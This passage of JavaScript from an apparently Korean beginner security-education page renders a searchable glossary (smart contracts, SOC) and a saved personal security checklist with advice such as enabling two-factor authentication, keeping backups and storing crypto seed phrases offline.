맛보기에서 거래 하나를 3번 따라가보기.'],['스마트 컨트랙트','Smart contract','블록체인 위에서 자동으로 실행되는 약속(프로그램)','그림: "돈을 받으면 자동으로 물건을 보낸다"고 적힌 자판기. 사람이 중간에 없어도 약속대로 움직이는 그림.','해보기: 크립토 보안 트랙의 스마트 컨트랙트 감사 맛보기에서 토큰 계약서 하나 읽어보기.'],['SOC','Security Operations Center','회사의 보안을 24시간 지켜보는 관제실. 알림을 보고 공격인지 확인하는 곳이에요.','그림: 큰 화면 여러 개 앞에서 알림을 지켜보는 사람들. 수상한 알림이 뜨면 확인하는 그림.','해보기: 크립토 보안 트랙의 "지금 내 위치"에서 첫 취업 목표로 SOC가 왜 흔한지 읽어보기.']];;
function gl(){const q=$('gq').value.trim().toLowerCase();const f=G.filter(([t,e,d])=>!q||t.toLowerCase().includes(q)||e.toLowerCase().includes(q)||d.includes(q));
  $('gl').innerHTML=f.map(([t,e,d,v,a])=>`<div><b>${esc(t)}</b><i>${esc(e)}</i><p>${esc(d)}</p>${v?`<p class="small">${esc(v)}</p>`:''}${a?`<p class="small">${esc(a)}</p>`:''}</div>`).join('');$('glEmpty').hidden=f.length>0;$('glCount').textContent=`${f.length}개 용어`}
if($('gq')){$('gq').addEventListener('input',gl);gl();}

/* ---------- 내 점검표 ---------- */
const C=[['중요한 계정에 2단계 인증 켜기','이메일, 은행, 거래소, 카카오·네이버 계정부터. 가능하면 문자보다 인증 앱이나 패스키로'],['비밀번호 재사용 그만하기','한 곳이 털리면 같은 비밀번호를 쓴 모든 곳이 위험해요'],['비밀번호 관리자 쓰기','긴 비밀번호를 외우지 않아도 되게 해줘요'],['휴대폰과 컴퓨터 자동 업데이트 켜기','대부분의 공격은 이미 고쳐진 취약점을 노려요'],['문자 속 링크 바로 누르지 않기','주소를 미리 보거나, 앱이나 즐겨찾기로 직접 들어가요'],['가족과 확인 질문 정하기','딥페이크 목소리 사기에 대비해요'],['중요한 파일 3-2-1 백업하기','랜섬웨어에 걸려도 백업이 있으면 돈을 낼 필요가 없어요'],['앱 권한과 SNS 공개 범위 점검하기','필요 없는 위치, 연락처 권한은 끄고 게시물 공개 범위를 확인해요'],['코인 지갑 시드 문구는 오프라인에 보관','사진, 메모 앱, 클라우드에 저장하지 않아요'],['공용 와이파이에서 금융 거래 피하기','꼭 해야 하면 휴대폰 데이터를 써요']];
const KEY='sec-basics-check-v2';let done={};try{done=JSON.parse(localStorage.getItem(KEY)||'{}')||{}}catch(e){}
function ck(){$('ck').innerHTML=C.map(([t,d],i)=>`<label><input type="checkbox" data-c="${i}" ${done[i]?'checked':''}><span>${esc(t)}<small>${esc(d)}</small></span></label>`).join('');ckScore()}
function ckScore(){const n=C.filter((_,i)=>done[i]).length;$('ckBar').style.width=(n/C.length*100)+'%';$('ckScore').textContent=`${n} / ${C.length} 완료${n===C.length?' · 기본 방어벽이 완성됐어요':''}`}
if($('ck')){
$('ck').addEventListener('change',e=>{const i=e.target.dataset.c;if(i==null)return;done[i]=e.target.checked;try{localStorage.setItem(KEY,JSON.stringify(done))}catch(err){}ckScore()});
ck();
}
}
